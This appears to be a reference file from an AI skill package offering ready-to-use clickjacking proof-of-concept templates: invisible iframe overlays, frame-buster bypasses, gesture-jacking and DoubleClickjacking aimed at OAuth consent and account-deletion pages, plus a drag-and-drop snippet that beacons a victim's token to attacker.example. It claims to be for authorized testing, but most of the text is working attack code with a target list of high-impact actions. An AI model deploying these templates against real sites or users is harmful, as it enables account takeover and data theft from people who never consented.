# Clickjacking / UI-Redress PoC Arsenal — `godmode-clickjacking`

Exhaustive PoC templates for framing and no-framing UI-redress attacks. **Authorized testing only** — host on your own origin, fire only at test accounts you own, never deliver to a real user. `SKILL.md` carries the curated subset.

Legend: `target.example` = target; `attacker.example`/`evil.test` = hosts you control.

---

## 1. Framability test

```html
<iframe src="https://target.example/account/delete" width="1000" height="700"></iframe>
<!-- Renders the real page => framable. Blank/refused => XFO/frame-ancestors enforced. -->
```

```bash
curl -sD - -o /dev/null https://target.example/account/delete | grep -iE 'x-frame-options|content-security-policy'
# Test sub-paths, API confirmations, legacy routes, and *.target.example subdomains — coverage is uneven.
```

## 2. Classic opacity overlay

```html
<!DOCTYPE html>
<style>
  #target { position:absolute; top:0; left:0; width:1000px; height:700px;
            opacity:0.0001; z-index:2; }          /* invisible but clickable */
  #decoy  { position:absolute; z-index:1; }
  #lureBtn{ position:absolute; top:330px; left:430px; }  /* sits under the real button */
</style>
<div id="decoy">
  <h1>You won! Click "Claim prize"</h1>
  <button id="lureBtn">Claim prize</button>
</div>
<iframe id="target" src="https://target.example/account/delete"></iframe>
<script>
  // Tune #target top/left so the real "Confirm delete" lands under #lureBtn.
  // Burp Clickbandit automates this alignment visually.
</script>
```

Cursor-tracking overlay (decoy follows the pointer so the real button is always under it):

```html
<div id="follow" style="position:fixed;z-index:1">Click here!</div>
<iframe id="t" style="position:fixed;opacity:.0001;z-index:2" src="https://target.example/..."></iframe>
<script>onmousemove=e=>{follow.style.left=e.clientX+'px';follow.style.top=e.clientY+'px';
  t.style.left=(e.clientX-BTN_X)+'px';t.style.top=(e.clientY-BTN_Y)+'px';};</script>
```

Chrome 121+ discards input to a cross-origin iframe that moved recently (blink-dev PSA, 2023-11-03), so moving the frame on every `mousemove` gets the click dropped in Chromium. Keep the frame static at click time and move only the decoy, or test in the victim's browser.

Session check before any overlay: a cross-site iframe only gets `SameSite=None; Secure` cookies (and Firefox/Safari partition or block those by default). With `Lax`/`Strict` session cookies the framed page is logged out; use a same-site origin or a top-level technique instead.

## 3. Prefilled-parameter clickjacking (GET-driven actions)

```html
<iframe src="https://target.example/account/email?email=attacker@evil.test"></iframe>
<!-- overlay a decoy over the "Update" button; one framed click commits the attacker's email -->
<iframe src="https://target.example/settings?privacy=public"></iframe>
<iframe src="https://target.example/share?to=attacker&role=admin"></iframe>
```

## 4. Frame-buster defeats (JS-only `top.location` busting)

```html
<!-- sandbox WITHOUT allow-top-navigation blocks the buster's attempt to navigate top -->
<iframe src="https://target.example/..." sandbox="allow-forms allow-scripts"></iframe>

<!-- onbeforeunload cancel trick -->
<iframe id="t" src="https://target.example/..."></iframe>
<script>window.onbeforeunload = () => 'stay';</script>

<!-- 204 No Content flood: repeatedly point a frame at a 204 so the buster's navigation is cancelled -->
<iframe name="n" src="https://target.example/..."></iframe>
<script>let c=0;const i=setInterval(()=>{if(c++>50)clearInterval(i);
  window.open('https://attacker.example/204','n');},1);</script>

<!-- double-framing: some busters only check top != self; nest two frames -->
<iframe src="https://attacker.example/inner-frame.html"></iframe>
<!-- inner-frame.html frames the target; buster sees parent != self but can't reach top -->
```

Modern `frame-ancestors` busting cannot be defeated this way → use gesture-jacking / DoubleClickjacking.

## 5. Gesture-jacking / Cross-Window Forgery (2024)

```html
<!-- Held keypress + #fragment focuses the target's confirm button. Authorized testing only. -->
<h1>Hold SPACE to prove you are human...</h1>
<div id="progress">[ hold... ]</div>
<script>
let fired = false;
addEventListener('keydown', e => {
  if ((e.key === ' ' || e.key === 'Enter') && !fired) {
    fired = true;
    // #allow-button must match the id of the sensitive confirm control on the target page.
    window.open('https://target.example/oauth/authorize?client_id=ATTACKER&response_type=code&scope=...#allow-button', '_blank');
  }
});
</script>
```

Variant: navigate the current window via the fragment and keep the keypress active so it lands on the focused element. Defense is app-side (remove/randomize the button `id`, require click not keypress).

## 6. DoubleClickjacking (2024)

Flow as published by Paulos Yibelo (evil.blog, December 2024): the decoy lives in a popup, the **opener** tab is navigated to the target, and the popup closes on `mousedown` so the rest of the double-click lands on the opener.

```html
<!-- opener.html on your origin. No framing, so XFO / frame-ancestors do not apply. -->
<button onclick="go()">Start</button>
<script>
const TARGET = 'https://target.example/oauth/authorize?client_id=TEST_CLIENT&response_type=code&scope=...';
function go() {
  const w = window.open('', '_blank', 'width=1000,height=700');
  w.document.write(`
    <div id="d" style="position:absolute;top:330px;left:430px;width:160px;height:40px;cursor:pointer">
      Double-click to continue</div>
    <script>
      // 1) after a short delay, navigate the ORIGINAL tab (the opener) to the sensitive page
      setTimeout(() => { opener.location = '${TARGET}'; }, 1000);
      // 2) first press closes this decoy window; 3) the second click lands on the opener's real button
      document.getElementById('d').addEventListener('mousedown', () => window.close());
    <\/script>`);
}
</script>
```

Align the decoy with the real button's position on the target page (same window size and offsets). Cookies: the opener navigation is a cross-site top-level GET, so `Lax` and `None` cookies are sent; a session held only in a `Strict` cookie is not. Published demos: Salesforce and Slack account takeover, extension and crypto-wallet prompts, and a mobile "doubletapjacking" variant. The published fix disables `form button` and submit inputs until a `mousemove` or `Tab` keydown on hover-capable devices.

## 7. Drag-and-drop exfiltration

```html
<!-- Lure the victim to DRAG a token from the framed page into an attacker drop zone. -->
<iframe id="t" style="opacity:.0001;position:absolute" src="https://target.example/profile"></iframe>
<div id="drop" ondrop="steal(event)" ondragover="event.preventDefault()"
     style="position:absolute;top:0;left:0;width:100%;height:100%">Drag the fish to the bowl!</div>
<script>function steal(e){e.preventDefault();
  navigator.sendBeacon('https://attacker.example/x', e.dataTransfer.getData('text'));}</script>
```

Feasibility depends on current browser drag-and-drop cross-origin restrictions — verify on the target browser.

## 8. Per-action target list (prioritize high-impact one-click confirms)

```text
account deletion     email change       password change      2FA disable/enrol
OAuth "Allow"        wallet "Sign"       privacy -> public    role/permission grant
fund transfer        API key create      session/device trust add-member
password manager autofill UI (extension clickjacking; dummy vault only)
file input (double-click into the file picker; Firefox CVE-2026-74978 / bug 2036097, fixed in Firefox 154)
```

## 10. SVG filter clickjacking (2025)

Needs a framable target. Primitives (Lyra Rebane, https://lyra.horse/blog/2025/12/svg-clickjacking/, 2025-12-04): `feTile` (isolate one pixel), `feBlend` difference and `feComposite` arithmetic (compare, threshold, logic gates), `feColorMatrix` (luminance to alpha), `feMorphology`, `feDisplacementMap`, `feImage`, `feFlood`. Use the author's public demos rather than building a new chain. Confirm the engine still paints SVG filters on cross-origin frames: WebKit restricts them, Chrome has an intent to ship the same restriction (target M150), Gecko allows them.

## 11. Extension UI clickjacking (2025)

Variants from Marek Tóth's DEF CON 33 research (August 2025): opacity 0 on the extension's injected root element, or on the page's `<html>`/`<body>` behind a screenshot, overlays that leave the autofill UI clickable, and a fake cookie banner or login pop-up as the lure. Test only against a dummy vault, and use the subdomain-autofill behaviour to rate subdomain XSS impact rather than building a credential stealer.

## 9. Safe-PoC checklist

```text
- Test account you own; benign reversible action (toggle a profile setting / change email to a
  second address you control / authorize a test OAuth app you registered), then revert.
- Capture: PoC HTML (your origin), screen recording of decoy -> real action, and the resulting
  server-side change, with timestamps.
- Never host on target infra or run against a real user's session.
```
